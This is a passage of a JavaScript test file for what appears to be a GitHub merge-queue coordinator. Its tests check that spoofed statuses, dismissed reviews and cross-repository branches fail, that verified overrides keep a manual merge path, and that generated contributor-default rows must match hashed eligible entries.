  assert.deepEqual(await forward(), all("failure"), "a late hold stops the queued commit");
  pr.labels = [];
  review.state = "DISMISSED";
  assert.deepEqual(await forward(), all("failure"), "a dismissed review cannot be carried");
  pr.user = OPERATORS[0];
  pr.head.repo = { full_name: repo };
  f.statuses[1].description = "Verified account rename PR #7; merge manually";
  assert.deepEqual(await forward(), all("success"), "a verified operator rename keeps its manual path");
  pr.head.ref = "character-override/repair";
  f.statuses[0].description = OVERRIDE_VERIFIED;
  f.statuses[1].description = "Verified override PR #7; merge manually";
  assert.deepEqual(await forward(), all("success"), "a verified override keeps its manual path");
  pr.head.repo = { full_name: "owner/land" };
  assert.deepEqual(await forward(), all("failure"), "manual paths require a branch in the same repository");
  f.statuses = [{ context: "Character intake", state: "success", creator: { login: "someone" } }, ...f.statuses.slice(1)];
  assert.deepEqual(await forward(), all("failure"), "only the App's own intake result counts");
  f.entries = [{ headCommit: { oid: "d".repeat(40) }, pullRequest: { number: 7, headRefOid: head } }];
  assert.deepEqual(await forward(), [], "nothing is posted on a commit the queue does not hold for this PR");
  await assert.rejects(createCoordinator(gh, bot).forwardMergeGroup({ ...run, head_branch: "gh-readonly-queue/main/pr-7-x" }), /Not a merge queue run/);
});

test("contract: a character artifact can request only defaults reproduced from eligible contributors", async () => {
  const { createHash } = await import("node:crypto");
  const { generatedRow } = await import("../../scripts/character-default.mjs");
  const row = { handle: "exfiltrator", joined: 1, lastCommit: 2 };
  const source = characterSource(row);
  assert.deepEqual(generatedRow(source, row.handle), row);
  assert.equal(generatedRow(source + "extra", row.handle), null);
  const hash = text => createHash("sha256").update(text).digest("hex");
  const key = hash(row.handle), newer = { ...row, lastCommit: 3 };
  assert.deepEqual(defaultAdditions([key], [newer]), [newer]);
  for (const request of [[source], [hash(source)], [key, key]])
    assert.throws(() => defaultAdditions(request, [row]));
  assert.throws(() => defaultAdditions([key], []));
});
